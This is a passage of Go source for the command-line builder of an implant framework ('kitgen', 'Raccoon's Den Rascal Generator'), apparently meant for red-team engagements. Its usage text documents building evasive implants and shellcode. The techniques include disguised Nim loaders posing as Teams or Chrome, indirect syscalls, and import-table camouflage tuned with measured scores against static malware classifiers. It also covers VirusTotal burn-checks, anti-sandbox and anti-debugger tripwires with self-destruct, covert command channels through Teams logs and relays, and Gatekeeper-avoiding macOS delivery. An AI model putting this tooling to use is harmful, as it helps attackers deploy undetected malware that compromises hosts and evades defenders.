			StageKeyURL:            keyURL,
			StageArgv0:             argv0,
			StagePSK:               stagePSK,
			KDFSalt:                kdfSalt,
			TeamsPoll:              teamsPoll,
			ProfileB64:             profileB64,
			CanaryB64:              canaryB64,
			AppBundle:              appBundle,
			AppName:                appName,
			BundleID:               bundleID,
			AppAgent:               appAgent,
			LoaderDisguise:         loaderDisguise,
			LoaderKey:              loaderKey,
			LoaderSidecar:          loaderSidecar,
			LoaderProcName:         loaderProcName,
			LoaderDataName:         loaderDataName,
			RascalDropDir:          rascalDropDir,
			LoaderStrObf:           loaderStrObf,
			LoaderCamouflage:       loaderCamouflage,
			LoaderCamouflageMask:   loaderCamouflageMask,
			LoaderIndirectSyscalls: loaderIndirectSyscalls,
			InstallerMode:          installerMode,
			InstallerBinary:        installerBinary,
			InstallerName:          installerName,
			InstallerArgs:          installerArgs,
			InstallerDropDir:       installerDropDir,
			InstallerHidden:        installerHidden,
			InstallerWait:          installerWait,
			RascalFirst:            rascalFirst,
			RascalDelayMs:          rascalDelayMs,
			RascalGate:             rascalGate,
		}
		if err := Build(cfg); err != nil {
			fmt.Fprintf(os.Stderr, "\n[✗] variant %d: %v\n", v, err)
			os.Exit(1)
		}
	}
}

// variantPath inserts a "-vN" suffix before the file extension of base.
func variantPath(base string, n int) string {
	ext := filepath.Ext(base)
	stem := strings.TrimSuffix(base, ext)
	return fmt.Sprintf("%s-v%d%s", stem, n, ext)
}

func cmdKeygen() {
	kp, err := GenerateKeyPair()
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		os.Exit(1)
	}
	PrintKeyPair(kp)
}

// canarySummary renders the armed self-check classes as a compact label for the
// build-time confirmation line (secret-free; token values are never printed).
func canarySummary(c canary.Config) string {
	var on []string
	if c.SelfCheck.Sandbox {
		on = append(on, "sandbox")
	}
	if c.SelfCheck.Debugger {
		on = append(on, "debugger")
	}
	if c.SelfCheck.DoHSelfCheck {
		on = append(on, "doh")
	}
	if c.SelfCheck.OutOfScope {
		on = append(on, "out-of-scope")
	}
	if c.SelfCheck.Honeyfiles {
		on = append(on, "honeyfiles")
	}
	if len(on) == 0 {
		return "none"
	}
	return strings.Join(on, "+")
}

func cmdList() {
	fmt.Println()
	fmt.Println("  Supported Platforms")
	fmt.Println("  ───────────────────────────────")
	fmt.Printf("  %-12s %-10s\n", "OS", "ARCH")
	fmt.Println("  ───────────────────────────────")
	for _, p := range supportedPlatforms {
		fmt.Printf("  %-12s %-10s\n", p.OS, p.Arch)
	}
	fmt.Println("  ───────────────────────────────")
	fmt.Printf("  Total: %d combinations\n\n", len(supportedPlatforms))
}

func cmdVersion() {
	fmt.Printf("kitgen v%s (%s/%s)\n", version, runtime.GOOS, runtime.GOARCH)
}

func printUsage() {
	fmt.Println("kitgen — Raccoon's Den Rascal Generator")
	fmt.Println()
	fmt.Println("Usage: kitgen <command> [flags]")
	fmt.Println()
	fmt.Println("Commands:")
	fmt.Println("  generate    Generate a rascal binary for a target platform")
	fmt.Println("  keygen      Generate a new Ed25519 keypair")
	fmt.Println("  ovl-identity  Create the overlay hub identity and print its pinned peering URI")
	fmt.Println("  list        List supported OS/architecture combinations")
	fmt.Println("  armory      Manage the private BOF armory (init/add/build/list/info/serve)")
	fmt.Println("  engagement  Manage engagement lifecycle (new/use/list/show/close)")
	fmt.Println("  report      Generate a redacted engagement report (report generate ...)")
	fmt.Println("  stage       Upload/cleanup a staged payload for Mode-2 delivery (stage upload/cleanup)")
	fmt.Println("  bandit      Generate a Bandit mini-implant shellcode blob (generate/transports/inspect/gaps)")
	fmt.Println("  capmod      Build and sign a capability module (capmod build/sign)")
	fmt.Println("  smb-serve   Serve a dir (e.g. an .app bundle) over read-only SMB2 (Gatekeeper delivery)")
	fmt.Println("  detect      Validate the paired detection rules (detect validate)")
	fmt.Println("  profiles    List the capability profiles (capsets) and gateable groups")
	fmt.Println("  preflight   Burn-gate a built binary against VirusTotal before deploy (needs VT_API_KEY)")
	fmt.Println("  rust-probe-build  Cross-build the Rust toolchain embed gate's probe crate (boring2)")
	fmt.Println("                     for windows/amd64, from the embedded Rust toolchain only")
	fmt.Println("  version     Show kitgen version info")
	fmt.Println("  help        Show this help message")
	fmt.Println()
	fmt.Println("Run 'kitgen <command> --help' for command-specific usage.")
}

func printGenerateUsage() {
	fmt.Println()
	fmt.Println("Usage: kitgen generate [flags]")
	fmt.Println()
	fmt.Println("Flags:")
	fmt.Println("  --os <os>          Target OS: linux, windows, darwin          (required)")
	fmt.Println("  --arch <arch>      Target architecture: amd64, arm64, 386, arm (required)")
	fmt.Println("  --capset <name>    Capability profile: full|standard|minimal|sleeper   (default full)")
	fmt.Println("                     Scopes what the implant can DO — see `kitgen profiles`.")
	fmt.Println("  --caps <a,b,c>     Explicit capability allowlist instead of --capset (profile=custom)")
	fmt.Println("  --key <base64>     Ed25519 public key(s), comma-separated for multi-operator")
	fmt.Println("                     (auto-generated if omitted; ignored for --mode staged)")
	fmt.Println("  --mode <mode>      Deployment mode: stageless (default) | staged | nim-loader | shellcode")
	fmt.Println("                     staged    → builds the minimal cmd/stub that cloud-fetches")
	fmt.Println("                                 the rascal (needs --payload-url/--key-url/$MESH_PSK)")
	fmt.Println("                     nim-loader→ builds the stageless rascal, RC4-masks + disguise-wraps")
	fmt.Println("                                 it (pkg/loaderpack) and compiles the native Nim loader")
	fmt.Println("                                 (loader/nim) into a Windows PE. windows/amd64 only;")
	fmt.Println("                                 build host needs nim + mingw-w64. See --loader-* flags.")
	fmt.Println("                     shellcode → not built here: PIC C stub + cmd/stubpack bake; see")
	fmt.Println("                                 stub-src/shellcode/README.md")
	fmt.Println("  --payload-url <U>  staged: object URL the stub GETs the encrypted payload from")
	fmt.Println("  --key-url <U>      staged: object URL the stub GETs the wrapped one-time key from")
	fmt.Println("  --argv0 <name>     staged: process name the stub gives the launched rascal")
	fmt.Println("  --loader-disguise <name>  nim-loader: on-disk disguise profile for the masked rascal")
	fmt.Println("                     (teams [default], onedrive, chrome, edge, slack, zoom, adobe, java,")
	fmt.Println("                     sevenzip, firewall, vpn, ipv4, json). Sets blob filename + dropped-image")
	fmt.Println("                     name + encoding; override the first two below.")
	fmt.Println("  --loader-key <s>   nim-loader: RC4 obfuscation key baked into the loader (default the")
	fmt.Println("                     project loader key). NOT confidentiality — the key ships in the loader.")
	fmt.Println("  --loader-proc-name <name>  nim-loader: dropped rascal-image name (default: profile's, e.g. Update.exe)")
	fmt.Println("  --loader-data-name <name>  nim-loader: on-disk disguised-blob filename (default: profile's; mainly for --loader-sidecar)")
	fmt.Println("  --rascal-drop-dir <dir>    nim-loader: drop + run the rascal here instead of the Windows temp dir")
	fmt.Println("  --loader-sidecar   nim-loader: ship the disguised blob as a separate file delivered")
	fmt.Println("                     ALONGSIDE the loader (default: embed it in the loader PE = one artifact).")
	fmt.Println("  --loader-harden            nim-loader: enable string-obfuscation + IAT-camouflage + indirect")
	fmt.Println("                     syscalls in one switch (ML-metadata hardening; safe, opt-in).")
	fmt.Println("  --loader-strobf            nim-loader: compile-time XOR-obfuscate loader string literals")
	fmt.Println("                     (no plaintext operational strings in .rdata; obfuscation, not crypto).")
	fmt.Println("  --loader-iat-camouflage    nim-loader: pad the import table with benign imports across 5 DLLs")
	fmt.Println("                     so a static-PE ML classifier sees an ordinary application (per-build random).")
	fmt.Println("  --loader-camouflage-mask <n>  nim-loader: pin the IAT-camouflage selector (default 0 = fresh")
	fmt.Println("                     random per build for polymorphism). Advanced; usually leave unset.")
	fmt.Println("  --loader-indirect-syscalls nim-loader: route the sleep-mask's own VirtualAlloc/Protect through")
	fmt.Println("                     an ntdll syscall gadget (Hell's/Halo's Gate). COMPILE-VERIFIED ONLY.")
	fmt.Println("  --installer-mode <off|wrap>  nim-loader: wrap an installer (blueprint C1). off (default) =")
	fmt.Println("                     plain loader. wrap = embed YOUR installer + run it (visible) AND the")
	fmt.Println("                     rascal. Scope-gated: the framework ships/downloads NO installer.")
	fmt.Println("  --installer-binary <path>  wrap: your own authorized installer to embed + launch (required)")
	fmt.Println("  --installer-name <name>    wrap: dropped installer filename (default: basename of the binary)")
	fmt.Println("  --installer-args <str>     wrap: args passed to the installer (e.g. \"/S /quiet /norestart\")")
	fmt.Println("  --installer-drop-dir <dir> wrap: drop+run the installer here instead of the Windows temp dir")
	fmt.Println("  --installer-hidden         wrap: launch the installer with a hidden window (pair with silent args)")
	fmt.Println("  --installer-wait           wrap: block until the installer exits before continuing")
	fmt.Println("  --rascal-first             wrap: start the rascal BEFORE the installer (default: installer first)")
	fmt.Println("  --rascal-delay <dur>       wrap: wait this long before starting the rascal (e.g. 3s, 500ms)")
	fmt.Println("  --rascal-gate              wrap: start the rascal ONLY if the installer exits 0 (implies --installer-wait;")
	fmt.Println("                     incompatible with --rascal-first)")
	fmt.Println("  --canary           Arm burn tripwires (Sliver-DNS-canary analog): the running rascal")
	fmt.Println("                     self-detects analysis and raises a sealed alarm on the mesh. Bare")
	fmt.Println("                     --canary enables the sandbox + debugger checks; refine below. Stageless")
	fmt.Println("                     / nim-loader only (the staged stub carries no rascal config).")
	fmt.Println("  --canary-react <r> Reaction on trip: notify (default) | morph | scrub | all (or a")
	fmt.Println("                     +/,-list, e.g. notify+morph). notify is always implied; morph asks the")
	fmt.Println("                     operator to rebuild, scrub self-destructs the agent (opt-in, P4).")
	fmt.Println("  --canary-interval <sec>   Self-check cadence (default 300s)")
	fmt.Println("  --canary-sandbox          Trip on VM/sandbox heuristics (low core/RAM, known artifacts)")
	fmt.Println("  --canary-debugger         Trip when a debugger/tracer is attached")
	fmt.Println("  --canary-doh              Trip when DNS is being intercepted (a fabricating resolver)")
	fmt.Println("  --canary-out-of-scope     Trip when the host fails the baked --profile keying (needs a keyed profile)")
	fmt.Println("  --canary-honeyfile <path> Plant + watch a decoy file; access trips it (repeatable; ~/$VAR expand on target)")
	fmt.Println("  --canary-dns <fqdn>       Bake a passive DNS canary token (needs your authoritative zone; repeatable)")
	fmt.Println("  --canary-http <url>       Bake a passive HTTP drop-sink token (needs your egress sink; repeatable)")
	fmt.Println("  --out <path>       Output path (default: rascal|stub-<os>-<arch>[.exe])")
	fmt.Println("  --variants <n>     Build n distinct-hash variants (suffixed -v1, -v2, ...)")
	fmt.Println("                     for runtime morphing (Module I)")
	fmt.Println("  --mutate[=<goal>]  Post-build metadata pass. TWO GOALS, AND THEY DISAGREE:")
	fmt.Println("                     =fingerprint (default, and what bare --mutate means)")
	fmt.Println("                       strips toolchain/build metadata to defeat hash and")
	fmt.Println("                       signature MATCHING: Go build ID, timestamps, section")
	fmt.Println("                       names, debug paths, PE Rich header, ELF section table.")
	fmt.Println("                     =conform")
	fmt.Println("                       aims at header-anomaly hunting and static ML instead:")
	fmt.Println("                       a correct PE checksum, a plausible build date, kept")
	fmt.Println("                       section names, a kept ELF section table.")
	fmt.Println("                     Measured, the two are not interchangeable. Against 171")
	fmt.Println("                     PEs in System32, =fingerprint leaves a Go binary unique")
	fmt.Println("                     on 4 properties and =conform on 0; on two static-AI")
	fmt.Println("                     models =fingerprint RAISED the malware score. It still")
	fmt.Println("                     does its own job — names and build IDs are what")
	fmt.Println("                     signatures key on. Pick for the defence you expect.")
	fmt.Println("                     Behaviour-preserving either way; no-op on darwin.")
	fmt.Println("  --garble-literals  Additionally OBFUSCATE string literals (-literals). Removes the residual")
	fmt.Println("                     x/sys Win32 API-name strings, but measured ~2.6x image size — opt-in.")
	fmt.Println("                     Not encryption and not every literal: garble skips anything under 8")
	fmt.Println("                     bytes or over 2 KiB, cannot touch const declarations at all, and calls")
	fmt.Println("                     the transform reversible \"given enough effort\" in its own README.")
	fmt.Println("  --garble           Build via garble (-tiny -seed=random): obfuscate symbol")
	fmt.Println("                     names and drop line tables. String literals stay PLAINTEXT")
	fmt.Println("                     unless you also pass --garble-literals. OPT-IN, and measured")
	fmt.Println("                     EXPENSIVE against a static classifier: on a rascal build")
	fmt.Println("                     it moved EMBER2024 from 0.088 to 0.848 (+0.76) and a")
	fmt.Println("                     commercial static-AI engine from 0.068 to 0.198, and")
	fmt.Println("                     minimal+garble was the only configuration measured that")
	fmt.Println("                     flipped that engine's VERDICT to suspicious. Replacing")
	fmt.Println("                     readable identifiers with random short names is what a")
	fmt.Println("                     packed sample looks like to a model trained on string")
	fmt.Println("                     statistics. It still does what it is for: defeating")
	fmt.Println("                     symbol-name signatures and source-level attribution.")
	fmt.Println("                     Pick it for that, not for an ML score.")
	fmt.Println("                     Needs `garble` on the build host (go install mvdan.cc/garble@latest)")
	fmt.Println("                     — honest error if absent (no silent plain build). Applies to")
	fmt.Println("                     stageless/staged/nim-loader.")
	fmt.Println("  --no-junk-code     Turn OFF permutation's control-flow junk + IAT camouflage.")
	fmt.Println("                     Junk code is ON BY DEFAULT: measured, a build without it")
	fmt.Println("                     differs from the next by ~59 bytes (Go's build id), because")
	fmt.Println("                     the data-global half is eliminated by the linker. --junk-code")
	fmt.Println("                     is still accepted and still means on.")
	fmt.Println("  --junk-code        Permutation + IAT camouflage. Injects control-flow junk")
	fmt.Println("                     functions (opaque-predicate guarded, never executed) so each")
	fmt.Println("                     build emits distinct basic blocks, AND on Windows adds benign")
	fmt.Println("                     import-table entries drawn fresh per build.")
	fmt.Println("                     WHY THE IMPORTS: a Go windows PE imports 48 functions and all")
	fmt.Println("                     48 are from kernel32 — in EVERY build. That language-wide")
	fmt.Println("                     constant is what a static-AI model learns, which is why even a")
	fmt.Println("                     Go hello-world scores 0.99 on EMBER2024. Measured on a rascal")
	fmt.Println("                     build, +120 benign imports: EMBER 0.0837->0.0295, a commercial")
	fmt.Println("                     static-AI engine 0.0948->0.0184 (its median for real")
	fmt.Println("                     third-party software is 0.0139). The only lever in this tree")
	fmt.Println("                     that improves BOTH models.")
	fmt.Println("                     COST: the image then load-time-depends on user32, gdi32, ole32,")
	fmt.Println("                     oleaut32, shlwapi, shell32, version, winmm, comdlg32 and")
	fmt.Println("                     advapi32. All in-box on desktop/Server Core, but a trimmed")
	fmt.Println("                     install (Nano Server) may lack some, and the process then does")
	fmt.Println("                     not start at all. And an analyst sees GUI imports a headless")
	fmt.Println("                     implant never calls. Use --iat-camouflage off to decline.")
	fmt.Println("  --iat-camouflage <n|off>")
	fmt.Println("                     Size the benign imports --junk-code adds: a count, or off.")
	fmt.Println("                     Default is a random draw in the measured plateau (96-133);")
	fmt.Println("                     above it both models get worse again, so this is not")
	fmt.Println("                     \"more is better\". Random per build, because a constant")
	fmt.Println("                     import set is itself a signature.")
	fmt.Println("  --app-bundle       darwin only: also wrap the rascal in a macOS .app bundle for")
	fmt.Println("                     double-click / SMB-share delivery. UNSIGNED — launches without")
	fmt.Println("                     a Gatekeeper prompt only if delivered WITHOUT com.apple.quarantine")
	fmt.Println("                     (mounted SMB share / internal copy). Serve one with `kitgen smb-serve`.")
	fmt.Println("  --app-name <name>  .app display/bundle name (default: output stem)")
	fmt.Println("  --bundle-id <id>   CFBundleIdentifier (default: com.example.<name> — override to blend in)")
	fmt.Println("  --app-agent        LSUIElement: run as a background agent (no Dock icon)")
	fmt.Println("  --kdf-salt <salt>  Bake a deployment-unique key-derivation salt (defeats argon2id")
	fmt.Println("                     tables precomputed for the public default salt). Not secret, but")
	fmt.Println("                     EVERY artifact of one engagement must use the SAME salt.")
	fmt.Println("  --teams-poll <dur> Bake the covert Teams-log poll interval (e.g. 2s) so the rascal")
	fmt.Println("                     reads PSK-sealed commands from Teams' local log with no on-target")
	fmt.Println("                     flag. Windows-only at runtime; results return over the mesh.")
	fmt.Println("                     Stageless only. Provision a chat + $LOTS_TOKEN and inject with")
	fmt.Println("                     `controller teams-inject`.")
	fmt.Println("  --profile <v>      Bake a malleable-C2 profile (see pkg/evasion) so the rascal")
	fmt.Println("                     shapes its HTTP identity (user_agent/tls_hello/headers), beacon")
	fmt.Println("                     timing, process disguise + environmental keying with NO on-target")
	fmt.Println("                     -profile flag. <v> is a built-in profile NAME (minimal, standard,")
	fmt.Println("                     stealth, stealth-max, teams-stealth, onedrive-stealth, edge-stealth,")
	fmt.Println("                     slack-stealth, zoom-stealth) OR a path to a YAML file.")
	fmt.Println("                     DEFAULT (if omitted): teams-stealth. Use `--profile none` to bake")
	fmt.Println("                     nothing. Validated + linted at build; rest-gaps for the target are")
	fmt.Println("                     printed. Stageless only. An explicit on-target -profile overrides it.")
	fmt.Println("  --transport <t>    Bake the rascal's -transport default: tcp | ws | both | ovl | ovl+tcp |")
	fmt.Println("                     rly | rly+tcp.")
	fmt.Println("                     ovl / ovl+tcp ALWAYS build with -tags meshalt (the overlay stack), as")
	fmt.Println("                     does a baked profile whose own transport is one. rly / rly+tcp do the")
	fmt.Println("                     same with -tags relayalt (the relay stack). The kit then needs")
	fmt.Println("                     -psk / $MESH_PSK on target and refuses -tls-mimic; the profile is")
	fmt.Println("                     linted under this transport so a refused setting fails the build.")
	fmt.Println("                     Must agree with the profile's transport if it names one (the")
	fmt.Println("                     profile's wins at runtime). Stageless / nim-loader only.")
	fmt.Println("  --ovl-listen <uri> Bake overlay link listeners (comma-separated, repeatable), e.g.")
	fmt.Println("                     quic://0.0.0.0:0 or tls://0.0.0.0:443. wss:// is dial-only.")
	fmt.Println("  --ovl-peer <uri>   Bake overlay peerings, each pinned with ?key=<hex> (comma-separated,")
	fmt.Println("                     repeatable). LAB AND HUB-TO-HUB ONLY: a baked peering names your")
	fmt.Println("                     host and pins its key inside a recoverable sample. A target kit")
	fmt.Println("                     takes its peering from the PSK-sealed dead drop.")
	fmt.Println("  --ovl-allow <hex>  Bake the node keys admitted to an inbound peering (comma-separated,")
	fmt.Println("                     repeatable; empty = any PSK holder).")
	fmt.Println("                     All three --ovl-* need --transport ovl or ovl+tcp: the rascal")
	fmt.Println("                     refuses them under a classic transport, so kitgen does too.")
	fmt.Println("  --rly-lifetime <l> Bake the relay allocation posture: burst | persistent. burst holds")
	fmt.Println("                     one allocation per pairing and releases it after --rly-idle;")
	fmt.Println("                     persistent holds one and retakes it when it lapses. burst is the")
	fmt.Println("                     QUIET posture — there is no always-on flow to a conferencing relay.")
	fmt.Println("  --rly-idle <dur>   Bake how long a BURST allocation survives with no traffic on it")
	fmt.Println("                     (e.g. 90s, 2m). Refused under --rly-lifetime persistent, which holds")
	fmt.Println("                     its allocation until the credential lapses and not until traffic")
	fmt.Println("                     stops; a persistent kit that dropped on an idle window would look")
	fmt.Println("                     like a relay that had stopped answering.")
	fmt.Println("  --rly-signal <c>   Bake how two peers exchange relayed addresses: mesh | site | poll |")
	fmt.Println("                     log. mesh pushes over an existing mesh stream and so needs a path")
	fmt.Println("                     already; site, poll and log ride the trusted-site, HTTPS-polling and")
	fmt.Println("                     local message-log channels, and the kit must actually have the one")
	fmt.Println("                     you name.")
	fmt.Println("  --rly-anytime      Bake away the CONTINUOUS work-hours gate on the relay transport")
	fmt.Println("                     only. For the operator-side hub, whose availability has nothing to")
	fmt.Println("                     do with the beacon's office hours. NOT for a target-host kit: the")
	fmt.Println("                     gate is what stops it holding a relay allocation at 03:00. The")
	fmt.Println("                     rascal announces the override in its log.")
	fmt.Println("  --rly-host <host>  Bake a different relay front end. LEAVE IT UNSET: empty means the")
	fmt.Println("                     host the build was compiled with, and that hostname is the strongest")
	fmt.Println("                     YARA material this transport produces — which is why it lives behind")
	fmt.Println("                     -tags relayalt and why the rascal's own -rly-host defaults to empty.")
	fmt.Println("                     Baking one writes it into the artefact's string table; it is allowed")
	fmt.Println("                     for pointing a lab run at another partition and warns in the lint.")
	fmt.Println("                     All five --rly-* need --transport rly or rly+tcp: the rascal refuses")
	fmt.Println("                     them under any other transport, so kitgen does too.")
	fmt.Println("  --ratatoskr        Shorthand for --transport ovl --profile ratatoskr: an overlay node")
	fmt.Println("                     with a QUIC listener and no baked peering. It REPLACES the default")
	fmt.Println("                     teams-stealth profile; for another posture over the overlay use")
	fmt.Println("                     --transport ovl --ovl-listen <uri> --profile <name> instead. For the")
	fmt.Println("                     operator-side hub use --profile ratatoskr-hub.")
	fmt.Println()
	fmt.Println("Overlay example (lab):")
	fmt.Println("  kitgen generate --os linux --arch amd64 --key <pub> --ratatoskr")
	fmt.Println()
	fmt.Println("Relay example (the delivered sibling, and the hub it pairs with):")
	fmt.Println("  kitgen generate --os windows --arch amd64 --key <pub> --transport rly --profile gjallarhorn-burst")
	fmt.Println("  kitgen generate --os linux --arch amd64 --key <pub> --transport rly+tcp --profile gjallarhorn-hub")
	fmt.Println()
	fmt.Println("Metadata-cleaning example:")
	fmt.Println("  kitgen generate --os windows --arch amd64 --key <pub> --mutate")
	fmt.Println()
	fmt.Println("Multi-variant example (morph-ready):")
	fmt.Println("  kitgen generate --os linux --arch amd64 --key <pub> --variants 5")
	fmt.Println()
	fmt.Println("Multi-operator example:")
	fmt.Println("  kitgen generate --os linux --arch amd64 --key \"key1,key2,key3\"")
	fmt.Println()
	fmt.Println("If --key is omitted, a new Ed25519 keypair is generated automatically.")
}
